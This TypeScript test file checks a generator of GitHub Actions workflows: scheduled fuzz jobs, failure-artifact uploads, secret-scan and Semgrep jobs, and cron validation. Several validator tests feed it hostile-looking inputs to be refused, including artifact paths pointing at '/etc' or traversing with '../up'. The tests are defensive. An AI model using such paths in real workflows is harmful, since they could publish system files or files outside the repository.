    // N-0009: a request that changes nothing isn't refused, so the owner gets no notice for it.
    expect(planJobs([{ ...contract, action: "update" }], "mesbot", pending).refused).toEqual([]);
    expect(planJobs([{ ...contract, action: "update" }], "mesbot", pending).unchanged[0]!.why).toBe(`${workflowPath("contract")} is already approved as this update asks for; it lands with the feature's pull request`);
    expect(withPending(EMPTY, [{ id: "H-0002", status: "open", change: rec, landed: false }], "o/mesbot").workflows).toEqual([]);
    expect(withPending(EMPTY, [{ id: "H-0002", status: "approved", change: rec, landed: false }], "o/other").workflows).toEqual([]);
  });

  it("AC-17: an approved item renders again from the test engineer's request; a changed render is a new diff asked again", () => {
    expect(filesDiff(rerender(rec, [[contract]], "mesbot", EMPTY)!.map((j) => j.file))).toBe(rec.diff);
    // As if approved under an older template: the same request renders differently today.
    const files = rec.files.map((f) => ({ ...f, content: f.content!.replace("timeout-minutes", "timeout-minutes-old") }));
    const old = { ...rec, files, diff: filesDiff(files) };
    const other = { ...contract, params: { ...contract.params, run: ["python", "-m", "pytest", "-x"] } };
    const again = rerender(old, [[other], [contract]], "mesbot", EMPTY)!;
    expect(filesDiff(again.map((j) => j.file))).toBe(rec.diff);
    expect(rerender(old, [[{ ...contract, job: "unit" }]], "mesbot", EMPTY)).toBeNull();
    const item = ciJobsItem({ feature: "F-005", repo: "o/mesbot", jobs: again, record: "r", diff: rec.diff, key: "k", again: true });
    expect((item.sections.File![0] as { engine: string }).engine).toContain("You approved an earlier version of these files");
    expect((item.sections.Recommendation![0] as { engine: string }).engine).toContain("commits these files to F-005's branch");
  });
});

describe("F-026 diff hash matches the hygiene auto-merge's", () => {
  it("diffHash over prFiles is what autoMergeHygiene compares", () => {
    const files = [{ path: ".github/workflows/factory-x.yml", content: "a\n", before: null }];
    expect(filesDiff(files)).toBe(diffHash([{ filename: ".github/workflows/factory-x.yml", status: "added", sha: blobSha("a\n") }]));
  });
});

describe("F-026 v6 FR-17, SR-15: scheduled-only jobs and failure artifacts (mesbot F-005 AC-14, AC-16)", () => {
  const fuzz = { repo: "mesbot", job: "fuzz", action: "add", template: "test-command", params: { runtime: py, run: ["python", "tests/fuzz_harness.py", "--artifact-dir", "fuzz-artifacts"], triggers: "scheduled", artifacts: [{ name: "crashing-input", path: "fuzz-artifacts" }], timeout_minutes: 30 }, covers: ["tests/test_deploy.py", "AC-14"], reason: "Bounded fuzz run." };

  it("AC-18: a scheduled-only job triggers only on its schedule and by hand, and uploads its artifacts only on failure from a pinned action", () => {
    const out = rendered(fuzz);
    const doc = YAML.parse(out.content) as { on: Record<string, unknown>; permissions: unknown; jobs: Record<string, { steps: Array<Record<string, unknown>> }> };
    expect(Object.keys(doc.on).sort()).toEqual(["schedule", "workflow_dispatch"]);
    expect(doc.permissions).toEqual({ contents: "read" });
    expect(out.content).not.toContain("secrets.");
    const steps = doc.jobs["factory-fuzz"]!.steps;
    expect(steps.at(-1)).toEqual({
      name: "Upload crashing-input on failure", if: "failure()", uses: catalogDoc.actions["upload-artifact"].uses,
      with: { name: "crashing-input", path: "fuzz-artifacts", "if-no-files-found": "ignore", "retention-days": 7, "include-hidden-files": false },
    });
    expect(catalogDoc.actions["upload-artifact"].uses).toMatch(/^actions\/upload-artifact@[0-9a-f]{40}$/);
    // The default stays as before: pull requests and pushes, and no upload step.
    const plain = YAML.parse(rendered(contract).content) as { on: Record<string, unknown>; jobs: Record<string, { steps: Array<Record<string, unknown>> }> };
    expect(Object.keys(plain.on).sort()).toEqual(["pull_request", "push", "workflow_dispatch"]);
    expect(JSON.stringify(plain.jobs)).not.toContain("upload-artifact");
  });

  it("AC-19: an artifact path outside the repo, a bad name, a repeated name, more than 3, or the options on another template are refused", () => {
    const withArt = (artifacts: unknown) => parseRequest({ ...fuzz, params: { ...fuzz.params, artifacts } });
    expect(withArt([{ name: "x", path: "/etc" }]).ok).toBe(false);
    expect(withArt([{ name: "x", path: "../up" }]).ok).toBe(false);
    expect(withArt([{ name: "Bad Name", path: "a" }]).ok).toBe(false);
    expect(withArt([{ name: "x", path: "a" }, { name: "x", path: "b" }]).ok).toBe(false);
    expect(withArt([1, 2, 3, 4].map((n) => ({ name: `a${n}`, path: "a" }))).ok).toBe(false);
    expect(withArt([{ name: "x", path: "a", retention: 90 }]).ok).toBe(false);
    expect(parseRequest({ ...fuzz, params: { ...fuzz.params, triggers: "push" } }).ok).toBe(false);
    expect(parseRequest({ ...contract, template: "coverage", params: { ...contract.params, report: "c.xml", min_percent: 50, triggers: "scheduled" } }).ok).toBe(false);
  });

  it("AC-18: the item names the scheduled-only job and the upload's risk, and doesn't ask to make it required", () => {
    const plan = planJobs([fuzz, contract], "mesbot", EMPTY);
    expect(plan.refused).toEqual([]);
    const item = ciJobsItem({ feature: "F-005", repo: "o/mesbot", jobs: plan.jobs, record: "r", diff: "0".repeat(64), key: "k" });
    const risks = JSON.stringify(item.sections.Risks);
    expect(risks).toContain("`fuzz`: Runs only weekly on main and when started by hand");
    expect(risks).toContain("`fuzz` uploads `fuzz-artifacts` as `crashing-input`");
    expect(risks).toContain("Anyone who can read the repo can download it");
    const rec = (item.sections.Recommendation![0] as { engine: string }).engine;
    expect(rec).toMatch(/mark `factory-contract` required/);
    expect(rec).not.toContain("factory-fuzz");
  });

  it("AC-18: a scheduled-only job covers no CI-only test on the pull request and is never asked to be required", () => {
    const rec = changeRecord("F-005", "o/mesbot", SHA, planJobs([fuzz], "mesbot", EMPTY).jobs);
    const ciOnly = [{ test: "tests/test_deploy.py" }];
    const landed: CiItem = { id: "H-0500", status: "approved", change: rec, landed: true };
    expect(ciOnlyCovered([{ ...landed, status: "open", landed: false }], ciOnly)).toBe(false);
    expect(ciHold({ items: [landed], ciOnly, required: [], specJobs: [], mainJobs: [] })).toEqual({ kind: "none" });
    const rejected: CiItem = { id: "H-0499", status: "rejected", change: changeRecord("F-005", "o/mesbot", SHA, planJobs([contract], "mesbot", EMPTY).jobs), landed: false };
    expect(ciHold({ items: [rejected, landed], ciOnly, required: [], specJobs: [], mainJobs: [] })).toMatchObject({ kind: "stuck" });
  });
});

describe("F-026 v7 FR-18: the local test run sees approved CI jobs before they land (mesbot T-0011)", () => {
  it("AC-20: approved, unlanded items' files are overlaid oldest first; landed, open and other repos' items are not", () => {
    const rec = (job: string, content: string | null) => ({ ...changeRecord("F-005", "o/mesbot", SHA, planJobs([{ ...contract, job }], "mesbot", EMPTY).jobs), files: [{ path: `.github/workflows/factory-${job}.yml`, content, before: null }] });
    const items: CiItem[] = [
      { id: "H-0005", status: "approved", landed: false, change: rec("fuzz", "new fuzz") },
      { id: "H-0002", status: "approved", landed: false, change: rec("fuzz", "old fuzz") },
      { id: "H-0003", status: "approved", landed: true, change: rec("contract", "landed") },
      { id: "H-0004", status: "open", landed: false, change: rec("open", "not yet") },
      { id: "H-0006", status: "approved", landed: false, change: { ...rec("other", "x"), repo: "o/other" } },
      { id: "H-0007", status: "approved", landed: false, change: rec("gone", null) },
    ];
    expect(approvedOverlay(items, "o/mesbot")).toEqual({
      items: ["H-0002", "H-0005", "H-0007"],
      files: [{ path: ".github/workflows/factory-fuzz.yml", content: "new fuzz" }, { path: ".github/workflows/factory-gone.yml", content: null }],
    });
    expect(approvedOverlay([], "o/mesbot")).toEqual({ items: [], files: [] });
  });
});

describe("F-026 v9 FR-20: Code Review and the judge see approved CI jobs before they land (mesbot D-0074)", () => {
  it("AC-23: the reviewer is told which checkout files are approved but not in the diff; nothing approved, nothing said", () => {
    const note = overlayNote({ items: ["H-0003", "H-0006"], files: [{ path: ".github/workflows/factory-fuzz.yml", content: "on: schedule" }, { path: ".github/workflows/factory-gone.yml", content: null }] });
    expect(note).toHaveLength(1);
    expect(note[0]).toContain("approved CI changes from H-0003, H-0006 (F-026 FR-20)");
    expect(note[0]).toContain(".github/workflows/factory-fuzz.yml, .github/workflows/factory-gone.yml (removed)");
    expect(note[0]).toContain("the diff below doesn't show them yet");
    expect(overlayNote({ items: [], files: [] })).toEqual([]);
  });

  it("AC-23: Code Review and validation checkouts get the overlay; CI and auto-merge checkouts don't", () => {
    const src = fs.readFileSync(path.join(__dirname, "../src/engine.ts"), "utf8");
    expect(src).toContain('reviewCheckout(p, f, ctx, "code-review", true)');
    expect(src).toContain('reviewCheckout(p, f, ctx, "validation", true)');
    expect(src).toContain('reviewCheckout(p, f, ctx, "ci")');
    expect(src).toContain('reviewCheckout(p, f, ctx, "auto-merge")');
    expect(src.match(/\.\.\.co\.overlay,/g)).toHaveLength(2);
  });
});

describe("F-026 v10 FR-21: the test run waits for the owner's answer on a CI item (mesbot H-0014, T-0014)", () => {
  it("AC-24: only the repo's open, unlanded items hold the run", () => {
    const rec = { ...changeRecord("F-005", "o/mesbot", SHA, planJobs([contract], "mesbot", EMPTY).jobs) };
    const items: CiItem[] = [
      { id: "H-0014", status: "open", landed: false, change: rec },
      { id: "H-0013", status: "approved", landed: false, change: rec },
      { id: "H-0012", status: "rejected", landed: false, change: rec },
      { id: "H-0011", status: "deferred", landed: false, change: rec },
      { id: "H-0010", status: "open", landed: false, change: { ...rec, repo: "o/other" } },
    ];
    expect(pendingCiItems(items, "o/mesbot")).toEqual(["H-0014"]);
    expect(pendingCiItems(items.slice(1), "o/mesbot")).toEqual([]);
  });
});

describe("F-026 v10 FR-22: secret scan with a weekly run and a pull-request range (mesbot F-005 FR-21)", () => {
  const scan = { repo: "mesbot", job: "secret-scan", action: "add", template: "gitleaks", params: { schedule: true, schedule_cron: "0 5 * * 0", pr_range: true }, covers: [], reason: "F-005 FR-21." };

  it("AC-25: a weekly full-history run, and on a pull request only its own commits, with the SHAs passed through env", () => {
    const out = rendered(scan);
    const doc = YAML.parse(out.content) as { on: Record<string, unknown>; jobs: Record<string, { steps: Array<Record<string, unknown>> }> };
    expect(Object.keys(doc.on).sort()).toEqual(["pull_request", "push", "schedule", "workflow_dispatch"]);
    expect(doc.on.schedule).toEqual([{ cron: "0 5 * * 0" }]);
    const steps = doc.jobs["factory-secret-scan"]!.steps;
    const pr = steps.find((x) => x.name === "Scan the pull request's commits")!;
    expect(pr).toMatchObject({ if: "github.event_name == 'pull_request'", env: { BASE_SHA: "${{ github.event.pull_request.base.sha }}", HEAD_SHA: "${{ github.event.pull_request.head.sha }}" } });
    expect(String(pr.run)).toContain('--log-opts="$BASE_SHA..$HEAD_SHA"');
    expect(String(pr.run)).not.toContain("${{");
    expect(steps.find((x) => x.name === "Scan history")).toMatchObject({ if: "github.event_name != 'pull_request'" });
    expect(renderedProblems(out.path, out.content)).toEqual([]);
    const item = ciJobsItem({ feature: "F-005", repo: "o/mesbot", jobs: planJobs([scan], "mesbot", EMPTY).jobs, record: "ci/x.json", diff: "d", key: "k" });
    expect(JSON.stringify(item)).toContain("scans only the pull request's own commits");
  });

  it("AC-25: without the options the scan is as before; schedule_cron without schedule is refused", () => {
    const plain = rendered({ ...scan, params: {} });
    expect(plain.content).not.toContain("schedule:");
    expect(plain.content).not.toContain("log-opts");
    expect(plain.content).not.toContain("if:");
    const refused = planJobs([{ ...scan, params: { schedule_cron: "0 5 * * 0" } }], "mesbot", EMPTY);
    expect(refused.jobs).toEqual([]);
    expect(refused.refused[0]!.why).toMatch(/schedule_cron needs schedule: true/);
  });
});

describe("F-026 v11 FR-23: Semgrep reports warnings without failing on them (mesbot F-005 FR-22)", () => {
  const sast = { repo: "mesbot", job: "static-analysis", action: "add", template: "semgrep", params: { configs: ["tests/semgrep/python.yml", "tests/semgrep/secrets.yml"], report_warnings: true }, covers: [], reason: "F-005 FR-22." };

  it("AC-26: an ERROR run that fails the job, then a WARNING run that only reports; without the option the file is as before", () => {
    const out = rendered(sast);
    const steps = (YAML.parse(out.content) as { jobs: Record<string, { steps: Array<Record<string, unknown>> }> }).jobs["factory-static-analysis"]!.steps;
    expect(steps.map((x) => x.name)).toEqual(["Check out", "Semgrep (ERROR fails the job)", "Semgrep warnings (report only)"]);
    expect(String(steps[1]!.run)).toMatch(/--severity ERROR .*--error$/);
    expect(steps[2]).toMatchObject({ if: "always()" });
    expect(String(steps[2]!.run)).toContain("--severity WARNING");
    expect(String(steps[2]!.run)).not.toContain("--error");
    expect(renderedProblems(out.path, out.content)).toEqual([]);
    const plain = rendered({ ...sast, params: { configs: sast.params.configs } });
    expect(plain.content).not.toContain("--severity");
    expect(plain.content).toContain("name: Semgrep\n");
  });
});

describe("F-026 v8 FR-19: a scheduled job may set its weekly time (mesbot F-005 A-001)", () => {
  const fuzz = { repo: "mesbot", job: "fuzz", action: "add", template: "test-command", params: { runtime: py, run: ["python", "tests/fuzz_harness.py"], triggers: "scheduled", schedule_cron: "0 6 * * 1" }, covers: ["AC-14"], reason: "Bounded fuzz run." };

  it("AC-21: the requested weekly time is rendered; without one the engine's spread time stays", () => {
    const doc = (raw: unknown) => YAML.parse(rendered(raw).content) as { on: { schedule?: Array<{ cron: string }> } };
    expect(doc(fuzz).on.schedule).toEqual([{ cron: "0 6 * * 1" }]);
    const { schedule_cron: _c, ...rest } = fuzz.params;
    expect(doc({ ...fuzz, params: rest }).on.schedule![0]!.cron).toMatch(/^\d{1,2} \d{1,2} \* \* [1-5]$/);
    expect(doc({ repo: "mesbot", job: "deps", action: "add", template: "osv-scanner", params: { schedule_cron: "30 23 * * 0" }, covers: [], reason: "r" }).on.schedule).toEqual([{ cron: "30 23 * * 0" }]);
  });

  it("AC-22: a time that isn't one fixed weekly time, or one on a job that doesn't run weekly, is refused", () => {
    const at = (c: string) => parseRequest({ ...fuzz, params: { ...fuzz.params, schedule_cron: c } }).ok;
    for (const bad of ["0 6 * * 1-5", "*/5 * * * *", "0 6 1 * *", "0 6 * * 7", "60 6 * * 1", "0 24 * * 1", "0 6 * * 1,3", "0 6 * * MON", "0 6 * * 1 # x"]) expect(at(bad)).toBe(false);
    expect(at("59 23 * * 6")).toBe(true);
    const q = parseRequest({ ...contract, params: { ...contract.params, schedule_cron: "0 6 * * 1" } });
    expect(!q.ok && q.error).toMatch(/schedule_cron needs schedule: true or triggers: scheduled/);
    expect(parseRequest({ ...contract, params: { ...contract.params, schedule: true, schedule_cron: "0 6 * * 1" } }).ok).toBe(true);
  });
});
